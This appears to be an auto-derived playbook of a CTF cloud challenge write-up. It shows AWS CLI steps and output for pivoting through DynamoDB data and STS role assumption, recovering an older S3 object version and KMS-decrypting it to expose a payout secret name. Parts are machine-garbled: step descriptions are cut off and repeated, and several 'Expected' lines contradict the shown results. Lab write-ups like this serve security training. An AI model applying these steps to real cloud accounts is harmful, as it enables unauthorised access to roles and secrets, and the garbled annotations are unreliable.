# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-68F7ACD42F321D1A`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: cloud/Bought Riot/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/cloud/Bought%20Riot/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

Bought Riot 22nd June 2026 Prepared By: kangwijen Challenge Author(s): kangwijen Difficulty: Easy

## Concept

Bought Riot 22nd June 2026 Prepared By: kangwijen Challenge Author(s): kangwijen Difficulty: Easy

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- AWS CLI basics
- IAM and STS role assumption with ExternalId
- DynamoDB Scan and S3 object version recovery

## Tools

python

## Phases

### recon: Step 1 - Scan the settlement table and confirm the live row

An IAM user named for auditing is a strong hint that DynamoDB or S3 read access is somewhere in scope. Listing tables and doing an unfiltered scan of supply-road-settlements is a reasonable first probe: 224 rows come back, every one of them a settlement_id with a status field and a note that flags it as not routable. The interesting row is whichever one does not carry that note. Since every item has a status attribute, a filter expression on that field is the fastest way to isolate the one row t

```bash
aws dynamodb scan --table-name supply-road-settlements

{
    "Items": [
        {
            "settlement_id": { "S": "ROAD-0021" },
            "status": { "S": "DRAFT" },
            "runner_external_id": { "S": "eastreach-runner-archived-0021" },
            "broker_code": { "S": "VEGA-PROXY" },
            "notes": { "S": "Not routable for the live supply road." }
        },
        {
            "settlement_id": { "S": "ROAD-0060" },
            "status": { "S": "VOID" },
            "runner_external_id": { "S": "eastreach-runner-stale-0060" },
            "broker_code": { "S": "ORION-BACKUP" },
            "notes": { "S": "Not routable for the live supply road." }
        },
        {
            "settlement_id": { "S": "ROAD-0155" },
            "status": { "S": "PENDING_AUDIT" },
            "runner_external_id": { "S": "eastreach-runner-pending-0155" },
            "broker_code": { "S": "ORION-BACKUP" },
            "notes": { "S": "Not routable for the live supply road." }
        },
        ...
    ],
    "Count": 224,
    "ScannedCount": 224,
    "ConsumedCapacity": null
}
```

### recon: Step 1 - Scan the settlement table and confirm the live row (command 2)

An IAM user named for auditing is a strong hint that DynamoDB or S3 read access is somewhere in scope. Listing tables and doing an unfiltered scan of supply-road-settlements is a reasonable first probe: 224 rows come back, every one of them a settlement_id with a status field and a note that flags it as not routable. The interesting row is whichever one does not carry that note. Since every item has a status attribute, a filter expression on that field is the fastest way to isolate the one row t

```bash
aws dynamodb scan \
  --table-name supply-road-settlements \
  --filter-expression "#s = :live" \
  --expression-attribute-names '{"#s":"status"}' \
  --expression-attribute-values '{":live":{"S":"LIVE"}}'

{
    "Items": [
        {
            "settlement_id": { "S": "ROAD-3D9C" },
            "status": { "S": "LIVE" },
            "runner_external_id": { "S": "eastreach-supply-road-runner-3d9c" },
            "broker_code": { "S": "EASTREACH-RELAY" },
            "scanner_role_arn": { "S": "arn:aws:iam::593847102664:role/supply-road-scanner" },
            "scanner_external_id": { "S": "eastreach-road-scanner-3d9c" },
            "vendor_ref": { "S": "eastreach-continuity" },
            "manifest_bucket": { "S": "supply-road-manifests" }
        }
    ],
    "Count": 1,
    "ScannedCount": 224,
    "ConsumedCapacity": null
}
```

### recon: Step 1 - Scan the settlement table and confirm the live row (command 3)

An IAM user named for auditing is a strong hint that DynamoDB or S3 read access is somewhere in scope. Listing tables and doing an unfiltered scan of supply-road-settlements is a reasonable first probe: 224 rows come back, every one of them a settlement_id with a status field and a note that flags it as not routable. The interesting row is whichever one does not carry that note. Since every item has a status attribute, a filter expression on that field is the fastest way to isolate the one row t

```bash
aws s3api list-objects-v2 --bucket supply-road-manifests

An error occurred (AccessDenied) when calling the ListObjectsV2 operation: User is not authorized to perform: s3:ListBucket
```

### recon: Step 2 - Assume the supply-road-scanner role

The LIVE row already handed over a scanner_role_arn and a scanner_external_id. An AssumeRole call that supplies both is the direct next move: The call succeeds on the first try, which confirms the ExternalId came from the right row. Export the scanner session credentials and confirm the new identity before doing anything else, since an ExternalId lifted from any other row is rejected by the trust policy and would leave the shell still authenticated as the auditor:

```bash
aws sts assume-role \
  --role-arn arn:aws:iam::593847102664:role/supply-road-scanner \
  --role-session-name road-scanner \
  --external-id eastreach-road-scanner-3d9c

{
    "Credentials": {
        "AccessKeyId": "",
        "SecretAccessKey": "",
        "SessionToken": "",
        "Expiration": "2026-07-14T08:01:23.992572+00:00"
    },
    "AssumedRoleUser": {
        "AssumedRoleId": "AROAEVM8ULTVABJEHH0Z:road-scanner",
        "Arn": "arn:aws:sts::593847102664:assumed-role/supply-road-scanner/road-scanner"
    }
}
```

### recon: Step 2 - Assume the supply-road-scanner role (command 2)

The LIVE row already handed over a scanner_role_arn and a scanner_external_id. An AssumeRole call that supplies both is the direct next move: The call succeeds on the first try, which confirms the ExternalId came from the right row. Export the scanner session credentials and confirm the new identity before doing anything else, since an ExternalId lifted from any other row is rejected by the trust policy and would leave the shell still authenticated as the auditor:

```bash
export AWS_ACCESS_KEY_ID=
export AWS_SECRET_ACCESS_KEY=
export AWS_SESSION_TOKEN=

aws sts get-caller-identity
{
    "UserId": "AROAEVM8ULTVABJEHH0Z:road-scanner",
    "Account": "593847102664",
    "Arn": "arn:aws:sts::593847102664:assumed-role/supply-road-scanner/road-scanner"
}
```

### analysis: Step 3 - List the routing bucket and inspect manifest versions

The DynamoDB row named a manifest_bucket. Now that the identity has changed, that bucket is worth listing again: This time the request goes through instead of returning AccessDenied, which confirms the scanner role is the one carrying the bucket permissions the auditor lacked. The bucket holds 188 objects total, spread across manifests/, compliance/, archives/, and routing-notes/ prefixes. Given the DynamoDB row already named the live settlement ROAD-3D9C, the object to look for is manifests/ROA

```bash
aws s3api list-objects-v2 --bucket supply-road-manifests

{
    "Contents": [
        {
            "Key": "archives/archive-4387.txt",
            "LastModified": "2026-07-14T07:00:10+00:00",
            "ETag": "\"097927d8a7a58e8421ce17edbac1f4cd\"",
            "Size": 129,
            "StorageClass": "STANDARD"
        },
        {
            "Key": "archives/audit-1542.txt",
            "LastModified": "2026-07-14T07:00:10+00:00",
            "ETag": "\"6fda8943059098c4a72c341f4ff37124\"",
            "Size": 133,
            "StorageClass": "STANDARD"
        },
        ...
    ],
    "RequestCharged": null,
    "Prefix": ""
}
```

**Expected:** returning AccessDenied, which confirms the scanner role is the one carrying the bucket permissions the auditor lacked.

### analysis: Step 3 - List the routing bucket and inspect manifest versions (command 2)

The DynamoDB row named a manifest_bucket. Now that the identity has changed, that bucket is worth listing again: This time the request goes through instead of returning AccessDenied, which confirms the scanner role is the one carrying the bucket permissions the auditor lacked. The bucket holds 188 objects total, spread across manifests/, compliance/, archives/, and routing-notes/ prefixes. Given the DynamoDB row already named the live settlement ROAD-3D9C, the object to look for is manifests/ROA

```bash
aws s3api get-object \
  --bucket supply-road-manifests \
  --key manifests/ROAD-3D9C.json \
  /tmp/latest-manifest.json

cat /tmp/latest-manifest.json
{
  "settlement_id": "ROAD-3D9C",
  "status": "COMPLIANCE_HOLD",
  "manifest_version": "2026-03",
  "note": "Routing manifest under compliance review. Sensitive fields redacted pending clearance from Road Compliance.",
  "broker_user": "REDACTED",
  "runner_role_arn": "REDACTED",
  "payout_secret_name": "REDACTED",
  "schema_version": "2026-03",
  "owner": "eastreach-logistics"
}
```

**Expected:** returning AccessDenied, which confirms the scanner role is the one carrying the bucket permissions the auditor lacked.

### analysis: Step 3 - List the routing bucket and inspect manifest versions (command 3)

The DynamoDB row named a manifest_bucket. Now that the identity has changed, that bucket is worth listing again: This time the request goes through instead of returning AccessDenied, which confirms the scanner role is the one carrying the bucket permissions the auditor lacked. The bucket holds 188 objects total, spread across manifests/, compliance/, archives/, and routing-notes/ prefixes. Given the DynamoDB row already named the live settlement ROAD-3D9C, the object to look for is manifests/ROA

```bash
aws s3api list-object-versions \
  --bucket supply-road-manifests \
  --prefix manifests/ROAD-3D9C.json

{
    "Versions": [
        {
            "ETag": "\"7c4be6991492f08f9f36dd75877a04c9\"",
            "Size": 382,
            "StorageClass": "STANDARD",
            "Key": "manifests/ROAD-3D9C.json",
            "VersionId": "46ebe5a2-577c-48da-a198-aefa015f2c13",
            "IsLatest": true,
            "LastModified": "2026-07-14T07:00:09+00:00"
        },
        {
            "ETag": "\"2f04d5b57d7287585670295d0d0a4304\"",
            "Size": 470,
            "StorageClass": "STANDARD",
            "Key": "manifests/ROAD-3D9C.json",
            "VersionId": "4b3c97ea-7788-42e7-b816-82d5df767f43",
            "IsLatest": false,
            "LastModified": "2026-07-14T07:00:09+00:00"
        }
    ],
    "RequestCharged": null,
    "Prefix": "manifests/ROAD-3D9C.json"
}
```

**Expected:** returning AccessDenied, which confirms the scanner role is the one carrying the bucket permissions the auditor lacked.

### exploitation: Step 4 - Recover the sealed manifest and KMS decrypt it

get-object only returns the latest version by default, so reaching the older one means passing its VersionId explicitly: ContentType: application/octet-stream on a key that otherwise holds JSON is the tell that this version is not meant to be read as text. Checking the raw bytes confirms it: The kms:v2: prefix followed by a key identifier is a KMS ciphertext envelope, so a straight kms:decrypt call against the blob should recover the pre-redaction manifest: The scanner role can decrypt with no e

```bash
aws s3api get-object \
  --bucket supply-road-manifests \
  --key manifests/ROAD-3D9C.json \
  --version-id 4b3c97ea-7788-42e7-b816-82d5df767f43 \
  /tmp/manifest.enc

{
    "AcceptRanges": "bytes",
    "LastModified": "2026-07-14T07:00:09+00:00",
    "ContentLength": 470,
    "ETag": "\"2f04d5b57d7287585670295d0d0a4304\"",
    "VersionId": "4b3c97ea-7788-42e7-b816-82d5df767f43",
    "ContentType": "application/octet-stream",
    "StorageClass": "STANDARD"
}
```

**Expected:** returns the latest version by default, so reaching the older one means passing its VersionId explicitly: ContentType: application/octet-stream on a key that otherwise holds JSON is the tell that this version is not meant to be read as text.

### exploitation: Step 4 - Recover the sealed manifest and KMS decrypt it (command 2)

get-object only returns the latest version by default, so reaching the older one means passing its VersionId explicitly: ContentType: application/octet-stream on a key that otherwise holds JSON is the tell that this version is not meant to be read as text. Checking the raw bytes confirms it: The kms:v2: prefix followed by a key identifier is a KMS ciphertext envelope, so a straight kms:decrypt call against the blob should recover the pre-redaction manifest: The scanner role can decrypt with no e

```bash
xxd /tmp/manifest.enc | head -3
00000000: 6b6d 733a 7632 3a31 3137 3633 3262 312d  kms:v2:117632b1-
00000010: 6234 6437 2d34 6138 642d 6133 3764 2d34  b4d7-4a8d-a37d-4
00000020: 3564 6631 6466 3362 6265 353a 6465 3965  5df1df3bbe5:de9e
```

**Expected:** returns the latest version by default, so reaching the older one means passing its VersionId explicitly: ContentType: application/octet-stream on a key that otherwise holds JSON is the tell that this version is not meant to be read as text.

### exploitation: Step 4 - Recover the sealed manifest and KMS decrypt it (command 3)

get-object only returns the latest version by default, so reaching the older one means passing its VersionId explicitly: ContentType: application/octet-stream on a key that otherwise holds JSON is the tell that this version is not meant to be read as text. Checking the raw bytes confirms it: The kms:v2: prefix followed by a key identifier is a KMS ciphertext envelope, so a straight kms:decrypt call against the blob should recover the pre-redaction manifest: The scanner role can decrypt with no e

```bash
aws kms decrypt \
  --ciphertext-blob fileb:///tmp/manifest.enc \
  --query Plaintext \
  --output text | base64 -d | python3 -m json.tool

{
    "settlement_table": "supply-road-settlements",
    "broker_user": "road-messenger",
    "runner_role_arn": "arn:aws:iam::593847102664:role/supply-road-runner",
    "payout_secret_name": "supply-road/payout/eastreach-relay-3d9c",
    "broker_code_template": "{broker_code}",
    "schema_version": "2026-01",
    "owner": "eastreach-logistics"
}
```

**Expected:** returns the latest version by default, so reaching the older one means passing its VersionId explicitly: ContentType: application/octet-stream on a key that otherwise holds JSON is the tell that this version is not meant to be read as text.

### analysis: Step 5 - Corroborate the settlement in DynamoDB

The manifest supplied a role ARN but no ExternalId for it. The DynamoDB row for ROAD-3D9C already carried a runner_external_id field during the earlier filtered scan, so reading that same item again as the scanner role confirms the value is still current before it goes into an AssumeRole call: runner_external_id: eastreach-supply-road-runner-3d9c is the missing piece for the second AssumeRole call, and status: LIVE on this same row confirms it is the correct one to use rather than one of the 223

```bash
aws dynamodb get-item \
  --table-name supply-road-settlements \
  --key '{"settlement_id":{"S":"ROAD-3D9C"}}'

{
    "Item": {
        "settlement_id":       { "S": "ROAD-3D9C" },
        "status":              { "S": "LIVE" },
        "scanner_role_arn":    { "S": "arn:aws:iam::593847102664:role/supply-road-scanner" },
        "scanner_external_id": { "S": "eastreach-road-scanner-3d9c" },
        "runner_external_id":  { "S": "eastreach-supply-road-runner-3d9c" },
        "broker_code":         { "S": "EASTREACH-RELAY" },
        "vendor_ref":          { "S": "eastreach-continuity" },
        "manifest_bucket":     { "S": "supply-road-manifests" }
    }
}
```

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `cloud/Bought Riot/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/cloud/Bought%20Riot/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
